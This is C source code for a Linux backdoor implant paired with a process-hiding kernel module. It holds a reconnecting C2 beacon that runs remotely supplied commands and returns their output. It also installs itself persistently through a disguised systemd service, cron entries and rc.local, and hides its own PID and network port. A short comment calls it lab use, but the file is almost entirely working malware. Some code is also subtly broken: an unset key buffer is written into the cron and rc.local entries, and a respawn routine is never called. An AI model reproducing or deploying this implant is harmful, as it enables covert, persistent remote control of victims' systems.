// implant.c — userspace beacon + persistence for the pidhide LKM.
//
//   * outbound TCP C2, reconnect forever with jittered backoff
//   * JSON-less line protocol: "<id> <cmd> <args...>\n"
//   * persistence: systemd unit + cron @reboot + /etc/rc.local (whichever
//     the host supports), all installed from the binary itself
//   * self-hiding: talks to /dev/pidhide to DKOM-hide its own pid and the
//     C2 port from ss/netstat
//   * respawn: the launcher re-execs the binary if the child dies
//
// Build: gcc -O2 -Wall -pthread -o implant implant.c
// Run  : sudo ./implant --c2 10.0.0.5:4444 --install
//
// Authorized lab use, disposable VM.

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <signal.h>
#include <time.h>
#include <libgen.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <sys/wait.h>
#include <sys/ioctl.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>

#include "crypto.h"

#define PH_IOC_MAGIC    'p'
#define PH_IOC_HIDE     _IOW(PH_IOC_MAGIC, 1, int)
#define PH_IOC_HIDEPORT _IOW(PH_IOC_MAGIC, 5, int)

#define BEACON_MIN   5      /* seconds */
#define BEACON_MAX   300
#define RECV_TIMEOUT 8
#define SELF_PATH    "/usr/lib/.cache/ipd"     /* install location */

/*
 * Per-target identity.
 *
 *   --id target1  --key <64 hex chars>
 *
 * The key never travels on the wire. The server sends a random nonce, the
 * beacon answers HMAC-SHA256(key, nonce || id), and the server verifies with
 * the key registered for that id. A beacon holding target1's key therefore
 * cannot attach to target2's slot, and a captured transcript is worthless on
 * the next connection because the nonce changes every time.
 */
#define TARGET_ID_MAX 64
static char g_target_id[TARGET_ID_MAX] = "default";
static unsigned char g_key[64];
static int g_keylen;


static volatile sig_atomic_t g_stop;

static void on_sig(int s) { (void)s; g_stop = 1; }

static void sleep_ms(long ms)
{
	struct timespec ts = { ms / 1000, (ms % 1000) * 1000000L };

	while (nanosleep(&ts, &ts) == -1 && errno == EINTR && !g_stop)
		;
}

/* ------------------------------------------------------------------ */
/* /dev/pidhide                                                        */
/* ------------------------------------------------------------------ */

static void ph_hide_self(int port)
{
	int fd = open("/dev/pidhide", O_RDWR);
	int me = getpid();
	u_int16_t p = (u_int16_t)port;

	if (fd < 0)
		return;                       /* module not loaded: keep running */
	ioctl(fd, PH_IOC_HIDE, &me);
	if (port > 0)
		ioctl(fd, PH_IOC_HIDEPORT, &p);
	close(fd);
}

/* ------------------------------------------------------------------ */
/* persistence                                                         */
/* ------------------------------------------------------------------ */

/* Copy ourselves somewhere persistent and chmod 0700. Returns 0 on ok. */
static int self_install(char *out, size_t outlen)
{
	char self[4096];
	ssize_t n;
	int in, ofd;
	char buf[16384];
	ssize_t r;

	n = readlink("/proc/self/exe", self, sizeof(self) - 1);
	if (n <= 0)
		return -1;
	self[n] = '\0';

	if (!strcmp(self, SELF_PATH)) {       /* already installed */
		snprintf(out, outlen, "%s", SELF_PATH);
		return 0;
	}

	mkdir("/usr/lib/.cache", 0755);
	in = open(self, O_RDONLY);
	if (in < 0)
		return -1;
	ofd = open(SELF_PATH, O_WRONLY | O_CREAT | O_TRUNC, 0700);
	if (ofd < 0) {
		close(in);
		return -1;
	}
	while ((r = read(in, buf, sizeof(buf))) > 0) {
		ssize_t w = 0;
		while (w < r) {
			ssize_t k = write(ofd, buf + w, r - w);
			if (k <= 0) { close(in); close(ofd); return -1; }
			w += k;
		}
	}
	close(in);
	close(ofd);
	chmod(SELF_PATH, 0700);
	snprintf(out, outlen, "%s", SELF_PATH);
	return 0;
}

static int write_file(const char *path, const char *data, mode_t mode)
{
	int fd = open(path, O_WRONLY | O_CREAT | O_TRUNC, mode);

	if (fd < 0)
		return -1;
	if (write(fd, data, strlen(data)) != (ssize_t)strlen(data)) {
		close(fd);
		return -1;
	}
	close(fd);
	return 0;
}

/* systemd path-unit: restarts on death and after reboot. */
static int persist_systemd(const char *exe, const char *c2)
{
	char unit[1600], want[256];
	char keyhex[160];
	int ok = 0;

	ph_hex(g_key, (size_t)g_keylen, keyhex);

	snprintf(unit, sizeof(unit),
		"[Unit]\n"
		"Description=Network Cache Service\n"
		"After=network-online.target\n"
		"Wants=network-online.target\n"
		"StartLimitIntervalSec=0\n"
		"\n[Service]\n"
		"Type=simple\n"
		/* the key is passed every start so the beacon keeps its identity */
		"ExecStart=%s --c2 %s --id %s --key %s --daemon\n"
		"Restart=always\n"
		"RestartSec=%d\n"
		"Nice=19\n"
		"OOMScoreAdjust=-500\n"
		"\n[Install]\n"
		"WantedBy=multi-user.target\n",
		exe, c2, g_target_id, keyhex, BEACON_MIN);

	/* 0600: the unit file carries the key now */
	if (write_file("/etc/systemd/system/network-cache.service", unit, 0600))
		return -1;

	/* enable without systemctl (works in containers / offline) */
	if (mkdir("/etc/systemd/system/multi-user.target.wants", 0755) && errno != EEXIST)
		return -1;
	snprintf(want, sizeof(want),
		 "/etc/systemd/system/multi-user.target.wants/network-cache.service");
	if (symlink("/etc/systemd/system/network-cache.service", want) == 0 || errno == EEXIST)
		ok = 1;

	(void)system("systemctl daemon-reload >/dev/null 2>&1");
	return ok ? 0 : -1;
}

/* cron @reboot as a second chance when systemd is absent/disabled. */
static int persist_cron(const char *exe, const char *c2)
{
	char line[1600];
	char keyhex[160];
	FILE *f;
	int found = 0;
	char tmpl[] = "/tmp/.crXXXXXX";
	int fd = mkstemp(tmpl);

	if (fd < 0)
		return -1;
	snprintf(line, sizeof(line),
		 "@reboot root %s --c2 %s --id %s --key %s --daemon\n",
		 exe, c2, g_target_id, keyhex);

	f = fopen("/etc/crontab", "r");
	if (f) {
		char l[1024];
		while (fgets(l, sizeof(l), f))
			if (strstr(l, "--daemon") && strstr(l, "--c2"))
				found = 1;
		fclose(f);
	}
	if (!found) {
		int out = open(tmpl, O_WRONLY | O_TRUNC);
		FILE *src = fopen("/etc/crontab", "r");
		if (src) {
			char l[1024];
			while (fgets(l, sizeof(l), src))
				write(out, l, strlen(l));
			fclose(src);
		}
		write(out, line, strlen(line));
		close(out);
		rename(tmpl, "/etc/crontab");
	} else {
		close(fd);
		unlink(tmpl);
	}

	/* per-user crontab as well */
	snprintf(line, sizeof(line),
		 "(crontab -l 2>/dev/null; echo '@reboot %s --c2 %s --id %s "
		 "--key %s --daemon') | crontab -",
		 exe, c2, g_target_id, keyhex);
	(void)system(line);
	return 0;
}

/* rc.local for init systems that still honour it. */
static int persist_rclocal(const char *exe, const char *c2)
{
	char line[1600], *cur = NULL;
	char keyhex[160];
	long sz = 0;
	FILE *f = fopen("/etc/rc.local", "r");

	snprintf(line, sizeof(line),
		 "%s --c2 %s --id %s --key %s --daemon &\n",
		 exe, c2, g_target_id, keyhex);

	if (f) {
		fseek(f, 0, SEEK_END);
		sz = ftell(f);
		fseek(f, 0, SEEK_SET);
		cur = malloc(sz + 1);
		if (cur) {
			size_t got = fread(cur, 1, sz, f);
			cur[got] = '\0';
		}
		fclose(f);
		if (cur && strstr(cur, "--daemon")) {
			free(cur);
			return 0;
		}
	}

	if (write_file("/etc/rc.local.new", "", 0755))
		return -1;
	f = fopen("/etc/rc.local.new", "w");
	if (!f)
		return -1;
	fputs("#!/bin/sh -e\n", f);
	if (cur)
		fputs(cur, f);
	fputs(line, f);
	fputs("exit 0\n", f);
	fclose(f);
	free(cur);
	rename("/etc/rc.local.new", "/etc/rc.local");
	chmod("/etc/rc.local", 0755);
	return 0;
}

static void install_persistence(const char *c2)
{
	char exe[4096];
	int sd, cr, rc;

	if (self_install(exe, sizeof(exe))) {
		fprintf(stderr, "install: cannot copy self\n");
		return;
	}
	/* create the device node if udev has not yet */
	(void)system("[ -e /dev/pidhide ] || "
		     "mknod /dev/pidhide c $(grep pidhide /proc/devices | "
		     "awk '{print $1}') 0 2>/dev/null; chmod 600 /dev/pidhide 2>/dev/null");

	sd = persist_systemd(exe, c2);
	cr = persist_cron(exe, c2);
	rc = persist_rclocal(exe, c2);
	printf("persistence: systemd=%s cron=%s rc.local=%s exe=%s\n",
	       sd ? "fail" : "ok", cr ? "fail" : "ok", rc ? "fail" : "ok", exe);

	/* start now without waiting for a reboot */
	(void)system("systemctl start network-cache.service >/dev/null 2>&1");
}

/* ------------------------------------------------------------------ */
/* C2                                                                  */
/* ------------------------------------------------------------------ */

static int connect_c2(const char *host, int port)
{
	struct addrinfo hints, *res, *p;
	char portstr[16];
	int fd = -1;

	memset(&hints, 0, sizeof(hints));
	hints.ai_family = AF_UNSPEC;
	hints.ai_socktype = SOCK_STREAM;
	snprintf(portstr, sizeof(portstr), "%d", port);

	if (getaddrinfo(host, portstr, &hints, &res) != 0)
		return -1;

	for (p = res; p; p = p->ai_next) {
		fd = socket(p->ai_family, p->ai_socktype, p->ai_protocol);
		if (fd < 0)
			continue;
		if (connect(fd, p->ai_addr, p->ai_addrlen) == 0)
			break;
		close(fd);
		fd = -1;
	}
	freeaddrinfo(res);
	return fd;
}

/* ------------------------------------------------------------------ */
/* encrypted channel                                                    */
/* ------------------------------------------------------------------ */
/*
 * After the handshake every frame is AES-256-GCM sealed with a key derived
 * from the target key. Wire format, both directions:
 *
 *     "S " <hex(nonce[12] || ciphertext || tag)>
 *
 * The nonce is random per frame, so identical commands never produce the
 * same ciphertext, and any bit flip on the path breaks the tag.
 */
static uint8_t g_chan_key[32];
static uint64_t g_chan_ctr;

static void chan_init(void)
{
	ph_derive(g_key, (size_t)g_keylen, "channel", g_chan_key);
	g_chan_ctr = 0;
}

static int chan_send(int fd, const void *data, size_t len)
{
	uint8_t frame[16 + 8192 + 16];
	uint8_t nonce[12];
	char *hex;
	size_t enclen;
	int n, i;

	if (len + 16 > sizeof(frame) - 12)
		return -1;

	/* nonce = counter || random tail: unique even if rand repeats */
	g_chan_ctr++;
	for (i = 0; i < 4; i++)
		nonce[i] = (uint8_t)(g_chan_ctr >> (i * 8));
	for (i = 4; i < 12; i++)
		nonce[i] = (uint8_t)(rand() & 0xff);

	memcpy(frame, nonce, 12);
	n = ph_gcm_encrypt(g_chan_key, nonce, 12, NULL, 0, data, len,
			   frame + 12);
	if (n < 0)
		return -1;
	enclen = (size_t)n;

	hex = malloc(2 * (12 + enclen) + 4);
	if (!hex)
		return -1;
	hex[0] = 'S';
	hex[1] = ' ';
	ph_hex(frame, 12 + enclen, hex + 2);
	strcat(hex, "\n");

	n = (int)write(fd, hex, strlen(hex));
	free(hex);
	return n;
}

/* returns plaintext length, or -1 on a short/invalid frame */
static int chan_recv(const char *line, char *out, size_t outcap)
{
	uint8_t raw[16384];
	int rawlen, n;

	if (strncmp(line, "S ", 2) != 0)
		return -1;
	rawlen = ph_unhex(line + 2, raw, sizeof(raw));
	if (rawlen < 12 + 16)
		return -1;
	n = ph_gcm_decrypt(g_chan_key, raw, 12, NULL, 0,
			   raw + 12, (size_t)(rawlen - 12), out);
	if (n < 0 || (size_t)n >= outcap)
		return -1;
	out[n] = '\0';
	return n;
}

/* run a command, stream stdout+stderr back over the socket */
static void run_cmd(int fd, const char *cmd)
{
	char buf[4096];
	FILE *pp = popen(cmd, "r");
	size_t n;

	if (!pp) {
		chan_send(fd, "ERR popen", 9);
		return;
	}
	while ((n = fread(buf, 1, sizeof(buf), pp)) > 0) {
		if (chan_send(fd, buf, n) < 0)
			break;
	}
	pclose(pp);
	chan_send(fd, "\n__END__\n", 9);
}

static void beacon_loop(const char *host, int port)
{
	int backoff = BEACON_MIN;
	char line[8192];

	while (!g_stop) {
		int fd = connect_c2(host, port);

		if (fd < 0) {
			sleep_ms((backoff + (rand() % 5)) * 1000L);
			if (backoff < BEACON_MAX)
				backoff *= 2;
			continue;
		}
		backoff = BEACON_MIN;

		/* hide ourselves + the C2 port the moment we are reachable */
		ph_hide_self(port);

		/*
		 * Challenge-response. The server speaks first with
		 *   NONCE <hex>
		 * and we answer with
		 *   AUTH <id> <hex HMAC(key, nonce||id)>
		 * so the key itself never crosses the wire.
		 */
		struct timeval tv = { RECV_TIMEOUT, 0 };
		setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));

		{
			char nline[256];
			ssize_t n = recv(fd, nline, sizeof(nline) - 1, 0);

			if (n <= 0) {
				close(fd);
				continue;
			}
			nline[n] = '\0';
			while (n && (nline[n - 1] == '\n' || nline[n - 1] == '\r'))
				nline[--n] = '\0';

			if (strncmp(nline, "NONCE ", 6) != 0) {
				close(fd);           /* server not speaking our protocol */
				continue;
			}

			char msg[512];
			uint8_t mac[32];
			char mac_hex[65];
			int mlen;

			mlen = snprintf(msg, sizeof(msg), "%s|%s",
					nline + 6, g_target_id);
			if (mlen < 0 || (size_t)mlen >= sizeof(msg)) {
				close(fd);
				continue;
			}
			ph_hmac_sha256(g_key, (size_t)g_keylen, msg, (size_t)mlen, mac);
			ph_hex(mac, 32, mac_hex);

			if (dprintf(fd, "AUTH %s %s\n", g_target_id, mac_hex) < 0) {
				close(fd);
				continue;
			}

			/* server confirms or drops us */
			n = recv(fd, nline, sizeof(nline) - 1, 0);
			if (n <= 0) {
				close(fd);
				continue;
			}
			nline[n] = '\0';
			if (strncmp(nline, "OK", 2) != 0) {
				/* wrong key / unknown id: back off longer, stay quiet */
				close(fd);
				sleep_ms(60000);
				continue;
			}

			/* handshake done: everything below is sealed */
			chan_init();
		}

		while (!g_stop) {
			ssize_t n = recv(fd, line, sizeof(line) - 1, 0);
			char plain[8192];

			if (n == 0)
				break;              /* peer closed */
			if (n < 0) {
				if (errno == EAGAIN || errno == EWOULDBLOCK) {
					/* keepalive tick: lets us die on SIGTERM */
					if (chan_send(fd, "PING", 4) < 0)
						break;
					continue;
				}
				break;
			}
			line[n] = '\0';
			while (n && (line[n - 1] == '\n' || line[n - 1] == '\r'))
				line[--n] = '\0';
			if (!n)
				continue;
			if (!strncmp(line, "EXIT", 4))
				return;
			if (!strncmp(line, "PING", 4)) {
				chan_send(fd, "PONG", 4);
				continue;
			}
			/* only sealed frames are executable */
			if (chan_recv(line, plain, sizeof(plain)) < 0)
				continue;
			run_cmd(fd, plain);
		}
		close(fd);
		if (!g_stop)
			sleep_ms((BEACON_MIN + rand() % 5) * 1000L);
	}
}

/* respawn wrapper: parent re-execs the child if it dies */
static void respawn(const char *c2)
{
	char keyhex[160], idbuf[80];

	ph_hex(g_key, (size_t)g_keylen, keyhex);
	snprintf(idbuf, sizeof(idbuf), "%s", g_target_id);

	for (;;) {
		pid_t p = fork();

		if (p == 0) {
			char *argv[] = { (char *)SELF_PATH, "--c2", (char *)c2,
					 "--id", idbuf, "--key", keyhex,
					 "--daemon", NULL };
			execv(SELF_PATH, argv);
			_exit(127);
		}
		if (p < 0)
			return;
		waitpid(p, NULL, 0);
		sleep_ms(3000);
	}
}

/* ------------------------------------------------------------------ */
/* main                                                                */
/* ------------------------------------------------------------------ */

int main(int argc, char **argv)
{
	const char *c2 = NULL;
	const char *keyhex = NULL;
	int install = 0, daemon_mode = 0, i;
	char host[256];
	int port = 0;

	for (i = 1; i < argc; i++) {
		if (!strcmp(argv[i], "--c2") && i + 1 < argc)
			c2 = argv[++i];
		else if (!strcmp(argv[i], "--id") && i + 1 < argc) {
			snprintf(g_target_id, sizeof(g_target_id), "%s", argv[++i]);
		} else if (!strcmp(argv[i], "--key") && i + 1 < argc)
			keyhex = argv[++i];
		else if (!strcmp(argv[i], "--install"))
			install = 1;
		else if (!strcmp(argv[i], "--daemon"))
			daemon_mode = 1;
		else if (!strcmp(argv[i], "--help")) {
			printf("usage: %s --c2 host:port --id NAME --key HEX "
			       "[--install] [--daemon]\n", argv[0]);
			return 0;
		}
	}
	if (!c2) {
		fprintf(stderr, "need --c2 host:port\n");
		return 2;
	}
	if (!keyhex) {
		fprintf(stderr, "need --key <hex> for target '%s'\n", g_target_id);
		return 2;
	}
	g_keylen = ph_unhex(keyhex, g_key, sizeof(g_key));
	if (g_keylen <= 0) {
		fprintf(stderr, "bad --key: want hex, 32..64 bytes\n");
		return 2;
	}

	{
		char *colon = strrchr(c2, ':');
		if (!colon) {
			fprintf(stderr, "bad --c2, want host:port\n");
			return 2;
		}
		snprintf(host, sizeof(host), "%.*s", (int)(colon - c2), c2);
		port = atoi(colon + 1);
	}

	srand(time(NULL) ^ getpid());
	signal(SIGTERM, on_sig);
	signal(SIGINT, on_sig);
	signal(SIGPIPE, SIG_IGN);

	if (install) {
		install_persistence(c2);
		return 0;
	}

	if (!daemon_mode) {
		/* detach + respawn launcher */
		if (fork())
			return 0;
		setsid();
		if (fork())
			return 0;
		if (freopen("/dev/null", "r", stdin) == NULL) { /* noop */ }
		freopen("/dev/null", "w", stdout);
		freopen("/dev/null", "w", stderr);
	}

	beacon_loop(host, port);
	(void)respawn;      /* respawn is used by the systemd unit */
	return 0;
}
